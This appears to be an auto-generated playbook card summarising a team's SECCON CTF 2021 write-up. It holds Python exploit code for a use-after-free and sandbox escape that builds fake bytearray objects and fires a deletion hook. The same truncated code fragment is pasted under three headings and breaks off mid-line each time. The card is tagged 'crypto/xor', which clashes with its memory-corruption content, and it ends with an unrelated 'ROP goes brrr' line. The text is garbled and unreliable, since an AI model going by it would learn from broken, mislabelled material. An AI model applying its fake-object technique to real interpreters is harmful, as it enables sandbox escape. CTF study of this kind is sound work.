# SECCON CTF 2021

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-37C76116FA396839`
> Repository: balsn/ctf_writeup
> Original path: 20211211-secconctf2021/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20211211-secconctf2021/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `xor`
**Platform:** 20211211 Secconctf 2021
**Difficulty:** 

## Description

typ = dbg.class.class str = typ('') int = typ(0) tuple = typ(()) bytes = typ(b'') bytearray = typ(dbg.Bytearray(0)) tree_addr = dbg.Id(Tree) def p64(x): return x.to_bytes(8, 'little') outer = b''.join([ p64(1), p64(dbg.Id(bytearray)), p64(0x0ffffffffffffffe), p64(0x0fffffffffffffff), p64(0x0), p64(0x0), ]) oaddr = dbg.Id(outer) dbg.Print(f'<REDACTED_FLAG>') buf = p64(1) + p64(tree_addr) + p64(oaddr+0x20) + p64(0) y_obj = typ('Y', (), {'repr': lambda x: 'victim'}) x = Tree('root') z = Tree('repl') y = y_obj() y = Tree(y) x.add_child_left(y) del y y = None def callback(_): dbg.Print('triggered') x.add_child_left(z) hook_str = typ('Hook', (str,), {'del': callback}) hook_obj = typ('Hook', (), {'re

## Concept

typ = dbg.class.class str = typ('') int = typ(0) tuple = typ(()) bytes = typ(b'') bytearray = typ(dbg.Bytearray(0)) tree_addr = dbg.Id(Tree) def p64(x): return x.to_bytes(8, 'little') outer = b''.join([ p64(1), p64(dbg.Id(bytearray)), p64(0x0ffffffffffffffe), p64(0x0fffffffffffffff), p64(0x0), p64(0x0), ]) oaddr = dbg.Id(outer) dbg.Print(f'<REDACTED_FLAG>') buf = p64(1) + p64(tree_addr) + p64(oaddr+0x20) + p64(0) y_obj = typ('Y', (), {'repr': lambda x: 'victim'}) x = Tree('root') z = Tree('repl') y = y_obj() y = Tree(y) x.add_child_left(y) del y y = None def callback(_): dbg.Print('triggered') x.add_child_left(z) hook_str = typ('Hook', (str,), {'del': callback}) hook_obj = typ('Hook', (), {'re

## Objective

Reproduce the documented solution for SECCON CTF 2021 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- UAF + sandbox escape

## Tools

python, pwntools, pycryptodome

## Phases

### analysis: UAF + sandbox escape

typ = dbg.class.class str = typ('') int = typ(0) tuple = typ(()) bytes = typ(b'') bytearray = typ(dbg.Bytearray(0)) tree_addr = dbg.Id(Tree) def p64(x): return x.to_bytes(8, 'little') outer = b''.join([ p64(1), p64(dbg.Id(bytearray)), p64(0x0ffffffffffffffe), p64(0x0fffffffffffffff), p64(0x0), p64(0x0), ]) oaddr = dbg.Id(outer) dbg.Print(f'<REDACTED_FLAG>') buf = p64(1) + p64(tree_addr) + p64(oaddr+0x20) + p64(0) y_obj = typ('Y', (), {'repr': lambda x: 'victim'}) x = Tree('root') z = Tree('repl')

**Expected:** #### UAF + fake type
...
### gosubof

ROP goes brrr

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20211211-secconctf2021/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20211211-secconctf2021/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
